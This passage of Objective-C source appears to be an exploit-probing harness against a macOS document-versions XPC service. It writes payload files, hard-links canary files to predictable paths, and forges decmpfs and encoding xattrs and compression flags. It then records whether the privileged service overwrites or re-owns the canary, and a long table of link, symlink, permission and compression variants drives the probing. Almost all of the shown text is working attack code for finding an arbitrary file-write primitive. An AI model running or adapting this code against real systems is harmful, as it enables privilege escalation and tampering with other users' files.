                                                NSString *nxDst = [nxSrc stringByAppendingString:@"_XXXXXX"];
                                                NSString *nxCanary = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_nx_canary_%d.txt", getpid()]];
                                                [@"NX_PAYLOAD_V114" writeToFile:nxSrc atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                [@"CANARY_NX_ORIG" writeToFile:nxCanary atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                unlink(nxAlias.fileSystemRepresentation);
                                                unlink(nxDst.fileSystemRepresentation);
                                                int nxAliRc = link(nxSrc.fileSystemRepresentation, nxAlias.fileSystemRepresentation);
                                                int nxLnkRc = link(nxCanary.fileSystemRepresentation, nxDst.fileSystemRepresentation);
                                                const char *teVal = "utf-8;134217984";
                                                int nxXaRc = setxattr(nxSrc.fileSystemRepresentation, "com.apple.TextEncoding", teVal, strlen(teVal), 0, 0);
                                                __block int nxOk = 0; __block NSString *nxErr = @"none";
                                                int nxFd = open(nxSrc.fileSystemRepresentation, O_RDONLY);
                                                if (nxFd >= 0) {
                                                    NSFileHandle *nxFh = [[NSFileHandle alloc] initWithFileDescriptor:nxFd closeOnDealloc:YES];
                                                    dispatch_semaphore_t nxSem = dispatch_semaphore_create(0);
                                                    id pNx = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) { nxErr = err.localizedDescription ?: @"xpc"; dispatch_semaphore_signal(nxSem); }];
                                                    NSDictionary *nxInfo = @{ @"kGSAdditionName": [NSString stringWithFormat:@"kp5_nx_%d", getpid()], @"kGSAdditionNameSpace": @"com.apple.documentversions" };
                                                    ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                        pNx, crAddSel, (int64_t)testRemoteId, nxFh, nxInfo, ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                            (void)cd1; (void)cd2;
                                                            nxOk = (info != nil && !e) ? 1 : 0;
                                                            if (e) nxErr = e.localizedDescription ?: @"err";
                                                            dispatch_semaphore_signal(nxSem);
                                                        });
                                                    dispatch_semaphore_wait(nxSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                                    [nxFh closeFile];
                                                }
                                                struct stat nxSt = {0};
                                                stat(nxCanary.fileSystemRepresentation, &nxSt);
                                                NSString *nxBody = [NSString stringWithContentsOfFile:nxCanary encoding:NSUTF8StringEncoding error:nil];
                                                [cfWriteHits addObject:[NSString stringWithFormat:@"n2xa=(a=%d,l=%d,xa=%d,ok=%d,e=%@,uid=%d,sz=%lld,nl=%u,b=%@)",
                                                                        nxAliRc, nxLnkRc, nxXaRc, nxOk, nxErr, (int)nxSt.st_uid, (long long)nxSt.st_size, (unsigned)nxSt.st_nlink, nxBody ?: @"nil"]];
                                                unlink(nxSrc.fileSystemRepresentation);
                                                unlink(nxAlias.fileSystemRepresentation);
                                                unlink(nxDst.fileSystemRepresentation);
                                                unlink(nxCanary.fileSystemRepresentation);
                                            }
                                            {
                                                NSString *ufSrc = [liveStgPfx stringByAppendingPathComponent:@"kp5_uf_src.txt"];
                                                NSString *ufDst = [ufSrc stringByAppendingString:@"_XXXXXX"];
                                                NSString *ufCanary = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_uf_canary_%d.txt", getpid()]];
                                                [@"UF_PAYLOAD_V114" writeToFile:ufSrc atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                [@"CANARY_UF_ORIG" writeToFile:ufCanary atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                unlink(ufDst.fileSystemRepresentation);
                                                int ufLnkRc = link(ufCanary.fileSystemRepresentation, ufDst.fileSystemRepresentation);
                                                static const uint8_t validDecmpUf[36] = {
                                                    'f','p','m','c', 0x03,0x00,0x00,0x00, 0x13,0x00,0x00,0x00, 0x00,0x00,0x00,0x00,
                                                    0xff,'U','F','_','C','O','M','P','R','E','S','S','E','D','_','V','1','1','4','!'
                                                };
                                                int ufXaRc = setxattr(ufSrc.fileSystemRepresentation, "com.apple.decmpfs", validDecmpUf, sizeof(validDecmpUf), 0, 0);
                                                int ufChgRc = chflags(ufSrc.fileSystemRepresentation, UF_COMPRESSED);
                                                __block int ufOk = 0; __block NSString *ufErr = @"none";
                                                int ufFd = open(ufSrc.fileSystemRepresentation, O_RDONLY);
                                                if (ufFd >= 0) {
                                                    NSFileHandle *ufFh = [[NSFileHandle alloc] initWithFileDescriptor:ufFd closeOnDealloc:YES];
                                                    dispatch_semaphore_t ufSem = dispatch_semaphore_create(0);
                                                    id pUf = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) { ufErr = err.localizedDescription ?: @"xpc"; dispatch_semaphore_signal(ufSem); }];
                                                    NSDictionary *ufInfo = @{ @"kGSAdditionName": [NSString stringWithFormat:@"kp5_uf_%d", getpid()], @"kGSAdditionNameSpace": @"com.apple.documentversions" };
                                                    ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                        pUf, crAddSel, (int64_t)testRemoteId, ufFh, ufInfo, ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                            (void)cd1; (void)cd2;
                                                            ufOk = (info != nil && !e) ? 1 : 0;
                                                            if (e) ufErr = e.localizedDescription ?: @"err";
                                                            dispatch_semaphore_signal(ufSem);
                                                        });
                                                    dispatch_semaphore_wait(ufSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                                    [ufFh closeFile];
                                                }
                                                struct stat ufSt = {0};
                                                stat(ufCanary.fileSystemRepresentation, &ufSt);
                                                NSString *ufBody = [NSString stringWithContentsOfFile:ufCanary encoding:NSUTF8StringEncoding error:nil];
                                                [cfWriteHits addObject:[NSString stringWithFormat:@"uf=(l=%d,xa=%d,cf=%d,ok=%d,e=%@,uid=%d,sz=%lld,nl=%u,b=%@)",
                                                                        ufLnkRc, ufXaRc, ufChgRc, ufOk, ufErr, (int)ufSt.st_uid, (long long)ufSt.st_size, (unsigned)ufSt.st_nlink, ufBody ?: @"nil"]];
                                                chflags(ufSrc.fileSystemRepresentation, 0);
                                                unlink(ufSrc.fileSystemRepresentation);
                                                unlink(ufDst.fileSystemRepresentation);
                                                unlink(ufCanary.fileSystemRepresentation);
                                            }
                                            // v5.0.116-149: st_nlink=2 + UF_COMPRESSED + nodst/same-dir/t4/decmpfs/raw/target-boundary variants
                                            {
                                                struct { const char *tag; BOOL useZlib; BOOL symDst; BOOL truncZero; BOOL preLinkDst; BOOL sameDirCan; BOOL noDecmp; BOOL useT4; BOOL skipChf; BOOL noAli; BOOL plainXa; BOOL roCan; BOOL docsCan; BOOL extraXa; BOOL forceChf; BOOL canUf; BOOL bigRaw; BOOL mode0Can; BOOL bigCan; BOOL canXa; BOOL roDirCan; BOOL big4kCan; BOOL hl2Can; BOOL symSrc; BOOL emptyCan; BOOL nodumpCan; BOOL twoAdd; BOOL appendCan; BOOL immutCan; BOOL cachesCan; BOOL big16kCan; BOOL postChf; BOOL symRealUf; int dpClass; BOOL big64kCan; BOOL zeroClaim; BOOL keepCanFd; BOOL keepCanRwFlock; BOOL badZlib; BOOL dirDst; BOOL roSrc; } n2uCases[108] = {
                                                    { "n2uf", NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2z3", YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2sym", YES, YES, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2uf0", YES, NO, YES, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2nodst", YES, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2uf_stg", YES, NO, YES, YES, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2dc_nodst", NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_nodst", NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2t4_nodst", YES, NO, YES, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_same_stg", NO, NO, NO, YES, YES, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_decmp_only", YES, NO, YES, YES, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n1_uf_dst", YES, NO, YES, YES, YES, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_data", YES, NO, NO, YES, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_ro", YES, NO, YES, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_xa_stg", NO, NO, NO, YES, YES, YES, NO, YES, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_fresh", YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_ro_data", YES, NO, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_tmp_ro", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_raw_nodst", NO, NO, YES, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_raw_ro", NO, NO, YES, YES, YES, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_raw_rw", NO, NO, YES, YES, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_zlib_ro", YES, NO, YES, YES, YES, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_z_nodst", YES, NO, YES, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_plain_ro_data", NO, NO, NO, YES, YES, YES, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_plain_rw", NO, NO, NO, YES, YES, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n1_dc_tmp_ro", YES, NO, NO, YES, NO, NO, NO, YES, YES, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_rw", YES, NO, YES, YES, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t4_ro", YES, NO, YES, YES, YES, NO, YES, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_sym_ro", YES, YES, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_raw_nodst_ro", NO, NO, YES, NO, YES, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_sym_tmp_ro", YES, YES, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_sym_stg_rw", YES, YES, NO, YES, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_sym_uf_ro", YES, YES, NO, YES, YES, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t4_valid_ro", YES, NO, YES, YES, YES, NO, YES, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_tmp_ro", YES, NO, YES, YES, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_tmp_rw", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_app_ro", YES, NO, YES, YES, NO, NO, NO, NO, NO, NO, YES, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_xattr", YES, NO, YES, YES, NO, NO, NO, NO, NO, NO, YES, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_sym_app_ro", YES, YES, NO, YES, NO, NO, NO, YES, NO, NO, YES, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_rw_tmp", YES, NO, YES, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_sym_t3_tmp", YES, YES, YES, YES, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_raw_full", NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_no_xa_ro", YES, NO, NO, YES, NO, YES, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_rw_data", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_uf_only_ro", NO, NO, NO, YES, NO, YES, NO, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_can_uf_ro", YES, NO, YES, YES, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_docs_rw", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_big_raw", NO, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_raw_same", NO, NO, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_big_rw", NO, NO, YES, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_mode0", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_raw32_ro", NO, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_xattr_tgt", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_ro_dir", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_4k_blk", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_hl2_ro", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_sym_src", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_empty_ro", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_nodump_ro", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_two_add", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_append_ro", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_chgd_ro", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_caches_ro", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_16k_ro", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_append_post", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, YES, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_chgd_post", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, YES, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_hl2_rw", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_sym_real_uf", YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, YES, 0, NO, NO, NO },
                                                    { "n2_dc_t3_dp_a", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 1, NO, NO, NO },
                                                    { "n2_dc_t3_dp_b", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 2, NO, NO, NO },
                                                    { "n2_dc_t3_dp_c", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 3, NO, NO, NO },
                                                    { "n2_dc_t3_untrunc_ro", YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_same_ro", YES, NO, YES, YES, YES, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_small_raw_rw", NO, NO, NO, YES, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_nonempty_xa", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_multi_xa_ro", YES, NO, NO, YES, NO, YES, NO, YES, NO, NO, YES, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_64k_ro", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, YES, NO, NO },
                                                    { "n2_dc_t3_zero_claim", NO, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, YES, NO },
                                                    { "n2_dc_t3_rw_xattr_tgt", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO },
                                                    { "n2_dc_t3_keep_fd", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, YES },
                                                    { "n2_dc_t3_dp_d", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 4, NO, NO, NO },
                                                    { "n2_dc_t3_rw_flock", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, YES, NO },
                                                    { "n2_dc_t3_bad_zlib", YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, YES },
                                                    { "n2_dc_can_uf_plain", NO, NO, NO, YES, NO, YES, NO, YES, NO, YES, YES, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_noali_ro", YES, NO, NO, YES, YES, NO, NO, YES, YES, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_noali_chf", YES, NO, NO, YES, YES, NO, NO, NO, YES, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_noali_tr0", YES, NO, YES, YES, YES, NO, NO, YES, YES, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO },
